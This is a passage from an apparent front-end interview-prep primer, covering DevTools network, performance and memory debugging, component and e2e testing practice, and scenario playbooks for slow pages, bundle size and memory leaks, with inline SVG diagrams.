  <rect x="14" y="146" width="50" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="39.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">DNS</text>
  <rect x="64" y="146" width="84" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="106.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">connect</text>
  <rect x="148" y="146" width="128" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="212.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">TTFB</text>
  <rect x="276" y="146" width="110" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="331.0" y="165.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">download</text>
  <text x="212" y="192" text-anchor="middle" font-size="11.5" fill="var(--accent)">long: server or CDN</text>
  <text x="338" y="192" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">long: size</text>
  <text x="200" y="220" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Find the long pole before optimising anything.</text>
  <text x="200" y="237" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Bar widths are illustrative.</text>
</svg>
```

- **Failures** — red 4xx/5xx, CORS errors (check the request's response headers for `Access-Control-Allow-*`), blocked mixed content.
- **Waterfalls** — bars show when each request starts/ends. A **staircase** (each request starts only after the previous finishes) means a dependency chain — a request waterfall — that you want to parallelize or preload.
- **Timing breakdown** (hover a bar): DNS → initial connection/TLS → **TTFB** (waiting for the server) → content download. A long TTFB is a server/CDN problem; long download is size/bandwidth.
- **Caching** — "from disk/memory cache" or a `304`; check `Cache-Control`/`ETag` on responses to confirm assets cache as intended.
- **Redundancy** — the same request fired 3×, or a huge unexpected payload.
- **Throttling** — set "Slow 4G" to feel what users feel; "Disable cache" to test first-load.

Reading a waterfall is the core skill for the "why is this page slow to load" scenario: find the long pole (big TTFB? a blocking chain? an oversized asset?) before optimizing anything.

### Q11. How do you use the Performance panel to diagnose jank?

Record a Performance profile while reproducing the jank (a scroll, an interaction), then read the **main-thread flame chart**.

What to look for:

- **Long tasks** — any task >50ms (flagged with a red triangle) blocks the main thread, so input can't be handled and frames drop. These are your INP/responsiveness killers.
- **The frame budget** — to hit 60fps you have ~16.6ms per frame. Frames that overrun show as dropped; the chart shows *what* overran (scripting/yellow, layout/purple, paint/green).
- **Forced reflow / layout thrashing** — purple "Layout" bars triggered repeatedly inside a script, with DevTools' "Forced reflow is a likely performance bottleneck" warning — you're reading a layout property (`offsetHeight`) after writing one, in a loop.
- **Scripting hot spots** — expand a long task to the call tree / bottom-up view to find the expensive function.

The workflow: record → find the longest task or the frame that blew the budget → drill into its call stack → attribute it to your code → fix (break up the task, defer work, batch DOM reads/writes, memoize). This panel is where the abstract "don't block the main thread" rule becomes a concrete, named function you can point at.

### Q12. How do you find a memory leak with the Memory panel?

A front-end leak = objects that stay reachable after they should be gone, so the heap grows over time (gradual slowdown, eventual crash). Find it by evidence, not guessing:

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 194" role="img" aria-label="A window listener holds a closure that holds a DOM node already removed from the page" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Why a detached node stays in memory</text>
  <rect x="14" y="44" width="78" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="53.0" y="65.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">window</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="92.0,61.0 107.0,61.0"/>
  <path d="M114.0,61.0L107.0,65.0L107.0,57.0Z" fill="var(--accent)"/>
  <rect x="114" y="44" width="78" height="34" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="153.0" y="65.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">listener</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="192.0,61.0 207.0,61.0"/>
  <path d="M214.0,61.0L207.0,65.0L207.0,57.0Z" fill="var(--accent)"/>
  <rect x="214" y="44" width="70" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="249.0" y="65.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">closure</text>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="284.0,61.0 299.0,61.0"/>
  <path d="M306.0,61.0L299.0,65.0L299.0,57.0Z" fill="var(--accent)"/>
  <rect x="306" y="44" width="80" height="34" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="346.0" y="65.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">node</text>
  <text x="346" y="94" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Detached</text>
  <text x="346" y="110" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">off the page</text>
  <text x="153" y="94" text-anchor="middle" font-size="11.5" fill="var(--accent)">never removed</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="386.0,132.0 21.0,132.0"/>
  <path d="M14.0,132.0L21.0,128.0L21.0,136.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="150" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Retainers: read back from the node to what holds it</text>
  <text x="200" y="182" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Remove the listener and the whole chain can be freed.</text>
</svg>
```

1. **Confirm growth** — use the Performance monitor or take **heap snapshots** before and after repeating an action (e.g. open a modal, close it, ×10). If heap climbs and never returns after GC, you're leaking.
2. **Compare snapshots** — take snapshot A, do the action N times, take snapshot B. Switch the summary to **"Objects allocated between A and B"** to see what survived that should have been freed.
3. **Filter to "Detached"** — detached DOM nodes (elements removed from the document but still referenced by JS) are the classic front-end leak; they show up as `Detached HTMLDivElement`.
4. **Follow retainers** — select a leaked object and read the **Retainers** tree to see *what still points to it* — usually a forgotten event listener, a `setInterval` never cleared, a closure capturing the node, or a growing global array/Map.

The usual culprits: listeners/timers not cleaned up on teardown, closures holding detached nodes, unbounded caches, and framework effects without cleanup. The Retainers path names the exact reference to remove — this is the diagnostic half of the runtime-performance topic's "memory leaks" list.

### Q13. Testing behaviour vs implementation — what's the practical difference in a component test?

**Implementation testing** asserts *how* the component works internally — state values, which private method ran, prop plumbing. **Behaviour testing** asserts *what the user can observe and do* — what's on screen, what happens on interaction.

```javascript
// ❌ implementation: couples the test to internals; breaks on refactor
expect(wrapper.state('isOpen')).toBe(true);
expect(wrapper.instance().handleToggle).toHaveBeenCalled();

// ✅ behaviour: survives refactors; tests what matters
await userEvent.click(screen.getByRole('button', { name: /menu/i }));
expect(screen.getByRole('menu')).toBeVisible();
```

The practical payoff: behaviour tests keep passing when you rename a state variable, switch class components to hooks, or restructure the DOM — as long as the user-facing behaviour is unchanged. Implementation tests fail on every such refactor, so they *punish* good refactoring and teams learn to avoid changing tested code. They also give false confidence: `state.isOpen === true` doesn't prove the menu actually rendered. Rule of thumb: if a test would break on a refactor that a user wouldn't notice, it's testing the wrong thing.

### Q14. Why are e2e tests flaky, and how do you reduce flakiness?

Flaky = nondeterministic pass/fail. Root causes in the browser:

- **Timing/async** — asserting before the app finished updating; the top cause.
- **Fixed sleeps** — `wait(500)` that's too short on a slow CI runner.
- **Shared/leftover state** — a previous test's data or a logged-in session bleeding into the next.
- **Real network/third parties** — an external API being slow or down.
- **Animations, focus, order-dependence.**

Fixes:

- **Auto-waiting / web-first assertions** — let Playwright wait for an element to be actionable/visible instead of sleeping; assert `toBeVisible()` which retries. Never a raw `sleep`.
- **Deterministic data** — reset the DB/seed per test; mock external/third-party calls (MSW or route interception) so only *your* system is under test.
- **Isolation** — independent tests, fresh context/storage per test, no order dependence.
- **Stable selectors** — role/label or dedicated `data-testid`, not brittle CSS paths.
- **Quarantine + fix** — never `retry` a flaky test into green and move on; retries hide real races. Track and fix them, because a flaky suite is one everyone learns to ignore.

### Q15. Your test passes in jsdom but the feature breaks in the real browser. What's going on and what do you do?

This is jsdom's simulation gap biting you. Likely causes:

- **Layout/geometry** — the feature depends on real sizes/positions (`getBoundingClientRect`, scroll, `IntersectionObserver` visibility) that jsdom fakes as zeros, so the test never exercised the real path.
- **Unimplemented/polyfilled APIs** — you mocked `matchMedia`/`ResizeObserver`/canvas in the test, so the test passed against the mock while the real API behaves differently.
- **CSS-dependent behaviour** — something hidden by `overflow`/media query renders "present" in jsdom (which doesn't do visual layout).
- **Real async/timing or browser quirks** — event ordering, microtask timing, or a WebKit/Blink difference jsdom can't model.

What to do: **move the assertion to the layer that can see the truth.** Add a **Playwright/Cypress** test for the geometry/rendering-dependent behaviour in a real browser; keep jsdom for the pure DOM-structure/logic parts. The lesson interviewers want: know *what jsdom can and can't tell you*, and don't trust a green jsdom test for something that fundamentally needs layout, paint, or real browser semantics.

### Q16. Given "the app feels slow after a while," how do you approach it?

"After a while" strongly implies a **leak or unbounded growth**, not a one-off slow load — so this is a runtime, not a loading, investigation. Approach it as evidence-gathering:

1. **Reproduce and characterize.** Does it degrade with *time*, with *actions repeated*, or with *data accumulating*? Use the app the way the reporter does. Watch the **Performance monitor** for a climbing JS heap / node count / listener count.
2. **Memory panel** — take heap snapshots before and after repeating the suspect action ×N; compare, filter to **detached nodes**, and follow **retainers** to the reference that won't die (a listener/timer/closure never cleaned up, or a Map/array that only grows).
3. **Performance panel** — if it's CPU rather than memory, record during the slow state and look for **long tasks** and **forced reflows** that weren't there when fresh (e.g. an ever-growing list re-rendered unvirtualized, or handlers stacking up).
4. **Fix the root cause** — clean up listeners/timers on teardown, bound caches, virtualize large lists, remove duplicate subscriptions.
5. **Verify** — re-run the snapshot/record loop and confirm the heap returns to baseline after GC and frames stay under budget.

The headline: **measure before you touch code**, and let the Memory/Performance panels name the exact culprit rather than guessing.

## Front-End Scenario & Interview Playbooks

### Summary

**What this topic covers**

This is the **pure-scenario** topic — no new browser theory, just structured ways to answer the open-ended questions a front-end interview actually turns on. It assembles the whole primer into playbooks for the questions that separate offers from rejections: **"what happens when you type a URL and press enter"** (the front-end half, in depth), **"this page is slow — diagnose and fix it,"** **"cut the bundle size,"** **"there's a memory leak — find it,"** **"design this component's data flow / a reusable component API,"** **"this list is janky — make it smooth,"** and the **machine-coding / build-a-widget** round. The 16 questions here are answer *frameworks* — the order to reason in, what to say out loud, the tradeoffs to name — each one leaning on the mechanics established in the earlier topics (critical rendering path, event loop, storage, HTTP/caching, Core Web Vitals, reflow vs repaint, hydration). Treat it as the "how to perform in the room" capstone.

**Mental model**

The meta-skill these questions test is **structured reasoning under ambiguity**, and every good answer follows the same shape: **clarify → measure/observe → hypothesize → act → verify → state tradeoffs.** Interviewers are not primarily checking whether you know the one right answer; they're watching *how you think* — do you jump to a fix, or do you first ask what "slow" means and where the evidence points? So the universal move is: **never optimize or design blind.** For a perf question that means "I'd measure first — which Core Web Vital, where's the time going in the waterfall / main thread" before naming a single technique. For a design question it means "what are the requirements, the data, the constraints" before drawing an API. Then **think out loud**: narrate your hypotheses and tradeoffs so the interviewer can follow (and nudge) your reasoning. The second mental model is **breadth-then-depth**: give the full map quickly ("DNS, TLS, request, HTML parse, CRP, JS, interactive"), then dive where they steer. Showing you know the whole landscape *and* can go deep on demand is exactly the senior signal.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 308" role="img" aria-label="A list of ten thousand rows rendered in full, next to the same list where only the rows around the viewport exist and are reused while scrolling" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text fill="currentColor" font-size="12.5" font-weight="600" x="200" y="15" text-anchor="middle">10,000 rows, about 30 in the DOM</text>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="75" y="44" text-anchor="middle">Render every row</text>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="62" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="70" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="78" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="86" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="94" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="102" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="110" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="118" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="126" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="134" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="142" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="150" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="158" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="166" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="174" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="182" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="190" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="198" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="206" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="214" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="222" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="230" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="238" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="20" y="246" width="110" height="5" rx="1"/>
  <text fill="currentColor" font-size="12.5" font-weight="600" x="265" y="44" text-anchor="middle">Render the visible rows</text>
  <rect fill="none" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3" x="206" y="58" width="118" height="198" rx="3"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="126" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="134" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="142" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="150" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="158" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="166" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="174" width="110" height="5" rx="1"/>
  <rect fill="currentColor" fill-opacity=".12" stroke="currentColor" stroke-opacity=".55" stroke-width="1.2" x="210" y="182" width="110" height="5" rx="1"/>
  <rect fill="none" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3" x="12" y="132" width="126" height="48" rx="3"/>
  <rect fill="none" stroke="var(--accent)" stroke-width="1.5" stroke-dasharray="4 3" x="202" y="132" width="126" height="48" rx="3"/>
  <text fill="var(--accent)" font-size="11.5" font-weight="600" x="146" y="154" text-anchor="start">screen</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="265" y="94" text-anchor="middle">empty spacer</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="265" y="226" text-anchor="middle">empty spacer</text>
  <path fill="var(--accent)" d="M334.0,184.0L342.0,179.5L342.0,188.5Z"/>
  <polyline stroke="var(--accent)" stroke-width="1.6" fill="none" points="334,128 350,128 350,184 342,184"/>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="356" y="152" text-anchor="start">reuse</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="75" y="276" text-anchor="middle">10,000 nodes to lay out</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="265" y="276" text-anchor="middle">spacer keeps scroll height</text>
  <text fill="currentColor" fill-opacity=".85" font-size="11.5" x="200" y="298" text-anchor="middle">A row that scrolls off one end is refilled at the other.</text>
</svg>
```

**Key terms**

- **Clarify-first** — open every scenario by pinning down scope/requirements/constraints before answering.
- **Measure-first** — never optimize on a guess; get the number (Web Vital, waterfall, profile) before acting.
- **LCP / INP / CLS** — the Core Web Vitals you'll be asked to diagnose and improve (loading / interactivity / stability).
- **Critical rendering path** — HTML→DOM, CSS→CSSOM, render tree → layout → paint → composite; the spine of the "type a URL" answer.
- **Main-thread budget** — the single thread running JS, layout, and paint; most jank/INP problems trace here.
- **Waterfall** — the request timing chart you read to find the loading bottleneck.
- **Virtualization / windowing** — rendering only visible list rows to keep large lists smooth.
- **Debounce vs throttle** — rate-limiting techniques for high-frequency events (input vs scroll/resize).
- **Component API design** — props/composition/state-ownership choices that make a component reusable without prop-explosion.
- **Controlled vs uncontrolled** — whether the parent owns a component's state (via props) or the component owns it internally.
- **Machine-coding round** — the live "build a working widget" exercise (typeahead, tabs, modal, todo).
- **Think out loud** — narrating hypotheses/tradeoffs so the interviewer follows your reasoning.

**Why interviewers ask this**

Scenario questions are the highest-signal part of a front-end loop because they're **unfakeable**: you can memorize what a closure is, but "here's a slow page, what do you do" reveals whether you've actually diagnosed real performance problems. The junior-vs-senior gap is stark. A junior lists techniques ("add lazy loading, use a CDN, memoize") without knowing which applies; a senior **measures first**, identifies the actual bottleneck, applies the *matching* fix, and names the tradeoff. On design questions, juniors reach for the most flexible/over-engineered API; seniors ask about requirements and pick the simplest thing that meets them, discussing state ownership and extension points. Interviewers also use these to test **communication** — a front-end engineer who can't reason out loud about a tradeoff can't collaborate on architecture. The machine-coding round adds a live-coding pressure test: can you build something small, correct, and accessible under time, while talking through your choices. These questions are where the offer is won or lost.

**Common confusions**

- "Jump straight to the fix." Naming techniques before measuring is the classic junior tell; clarify and measure first, every time.
- "There's one right answer." They want your *reasoning and tradeoffs*, not a memorized checklist.
- "More flexible API = better design." Over-engineered, prop-exploded components are a red flag; simplest-that-works wins.
- "Slow = one thing." Loading-slow (LCP/waterfall) and runtime-slow (INP/jank) are different problems with different tools; say which.
- "Optimize everything." Find the *bottleneck* and fix that; micro-optimizing the non-critical path wastes the round.
- "Silence while thinking." Not narrating loses the signal the interviewer is grading; think out loud.
- "The 'type a URL' answer is about the network only." The front-end half — parse, CRP, JS execution, interactivity — is where you show depth.

**What follows from this topic**

Nothing new follows — this is the synthesis, so it pulls *back* into everything. "Type a URL" walks the network topics (DNS/TLS/HTTP) into the critical-rendering-path and JS-engine topics. "Diagnose slow" and "fix the leak" apply the Testing & Debugging panels and the runtime-performance/Core-Web-Vitals material. "Cut the bundle" is the Architecture & Build Tooling topic in action. "Make the list smooth" is reflow/repaint, the event loop, debounce/throttle, and virtualization together. "Design the component API" leans on state-and-data-fetching and accessibility. If a scenario answer feels thin, the gap points you at the underlying topic to reinforce — this capstone is a diagnostic for the rest of the primer.

### Q1. "You type a URL and press Enter." Walk through the front-end half in depth.

Give the map, then go deep on the browser side (the network side is the Networking primer's territory — acknowledge it and move on):

**1. Network preamble (briefly):** URL parsed → **DNS** resolves the host → **TCP + TLS** handshake (or QUIC for HTTP/3) → HTTP request sent → server responds with the HTML.

**2. HTML parsing → DOM:** the browser streams the HTML and the parser builds the **DOM tree** incrementally. It doesn't wait for the whole file.

**3. Subresource discovery:** as it parses, it finds `<link rel=stylesheet>`, `<script>`, images. CSS is **render-blocking**; a synchronous `<script>` is **parser-blocking** (it pauses DOM construction until fetched+executed) — `defer`/`async`/`type=module` change that.

**4. CSSOM + render tree:** CSS is parsed into the **CSSOM**; DOM + CSSOM combine into the **render tree** (visible nodes with computed styles).

**5. Critical rendering path:** **layout/reflow** computes geometry → **paint** produces pixels → **composite** assembles layers on the GPU. First meaningful pixels appear here (FCP, then LCP for the largest element).

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="HTML becomes the DOM and CSS the CSSOM, which combine into the render tree, then layout, paint and composite" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">From HTML to pixels</text>
  <rect x="14" y="36" width="70" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="49.0" y="55.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">HTML</text>
  <rect x="14" y="88" width="70" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="49.0" y="107.2" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">CSS</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="84.0,51.0 109.0,51.0"/>
  <path d="M116.0,51.0L109.0,55.0L109.0,47.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="84.0,103.0 109.0,103.0"/>
  <path d="M116.0,103.0L109.0,107.0L109.0,99.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="116" y="36" width="84" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="158.0" y="55.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">DOM</text>
  <rect x="116" y="88" width="84" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="158.0" y="107.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">CSSOM</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,51.0 228.0,51.0 228.0,77.0 245.0,77.0"/>
  <path d="M252.0,77.0L245.0,81.0L245.0,73.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="200.0,103.0 228.0,103.0 228.0,77.0 245.0,77.0"/>
  <path d="M252.0,77.0L245.0,81.0L245.0,73.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="252" y="62" width="134" height="30" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="319.0" y="81.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">render tree</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="319.0,92.0 319.0,134.0 73.0,134.0 73.0,141.0"/>
  <path d="M73.0,148.0L69.0,141.0L77.0,141.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="14" y="148" width="114" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="71.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">layout</text>
  <text x="71" y="194" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">geometry</text>
  <rect x="143" y="148" width="114" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="200.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">paint</text>
  <text x="200" y="194" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">pixels</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="128.0,163.0 136.0,163.0"/>
  <path d="M143.0,163.0L136.0,167.0L136.0,159.0Z" fill="currentColor" fill-opacity=".75"/>
  <rect x="272" y="148" width="114" height="30" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="329.0" y="167.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">composite</text>
  <text x="329" y="194" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">GPU layers</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="257.0,163.0 265.0,163.0"/>
  <path d="M272.0,163.0L265.0,167.0L265.0,159.0Z" fill="currentColor" fill-opacity=".75"/>
  <text x="200" y="226" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">CSS blocks rendering. A synchronous script blocks parsing.</text>
  <text x="200" y="243" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">The steps interleave: parsing does not wait for the file.</text>
</svg>
```

**6. JavaScript executes:** scripts run on the **main thread** — for an SPA/SSR app this is where the framework boots and, for SSR, **hydration** attaches listeners to server HTML (the TTI gap).

**7. Interactive:** the **event loop** now processes input; the page responds (INP measures this).

Depth signal: mention that steps 2–6 interleave (the parser, network, and main thread cooperate), that render-blocking CSS and parser-blocking JS are the levers on first paint, and that this is exactly the path LCP optimization targets.

### Q2. "This page is slow." How do you diagnose and fix it?

The whole answer is **measure first, then fix the bottleneck** — say that up front, it's the signal they want.

**1. Clarify what "slow" means.** Slow to *load* (blank/late first paint) or slow to *respond* (janky, laggy interactions)? Which page, which device/network, first visit or repeat? These point at different tools.

**2. Measure.**
- Loading-slow → **Lighthouse** for a lab overview, then the **Network waterfall** (long TTFB? a render-blocking chain? an oversized asset?) and **LCP** attribution.
- Runtime-slow → the **Performance panel**: long tasks, dropped frames, forced reflows; **INP** for interaction latency.

**3. Find the bottleneck, then apply the *matching* fix:**
- Big TTFB → server/CDN/caching (add `Cache-Control`, edge cache, faster origin).
- Render-blocking CSS/JS → inline critical CSS, `defer`/`async`, preload the LCP image.
- Huge JS bundle → code-split, tree-shake, lazy-load (the bundle-size playbook).
- Long tasks / jank → break up work, move CPU to a Web Worker, virtualize lists.
- CLS → set image/embed dimensions, reserve space.

**4. Verify** the metric improved and note the **tradeoff** (e.g. inlining critical CSS helps first paint but can't be cached separately). Refusing to name a fix before measuring is the point.

### Q3. "Cut this app's bundle size." What's your plan?

**Measure, then cut the biggest thing, then prevent regressions.**

**1. Analyze** — run a bundle analyzer for a treemap. Identify: the largest single deps, duplicated packages (two React copies), whole libraries used for one function, and code that could be deferred.

**2. Cut, in leverage order:**
- **Code-split by route** and behind interactions with dynamic `import()` — the initial chunk should hold only first-screen code.
- **Fix import shape** — `lodash/debounce` or `lodash-es`, not `import _ from 'lodash'`; per-icon imports.
- **Swap heavy deps** — `moment` → `date-fns`/`Temporal`; drop a UI kit used for 3 components.
- **Ensure tree-shaking works** — ESM deps, `sideEffects` correct, no premature transpile-to-CJS.
- **Dedupe** versions; **defer** analytics/widgets/polyfills (feature-detect).

**3. Verify and lock it in** — re-measure gzipped/brotli size on the critical path, then add a **bundle budget** (size-limit / `performance.hints: error`) to CI so the next `npm install` of something huge fails the PR.

The senior framing: JS is downloaded *and* parsed *and* executed on the main thread, so bytes cut here pay off in LCP *and* INP — it's the highest-leverage perf work, but do it by evidence (analyzer) not by guessing.

### Q4. "There's a memory leak." How do you find and fix it?

Evidence-driven, using the Memory panel — never guess.

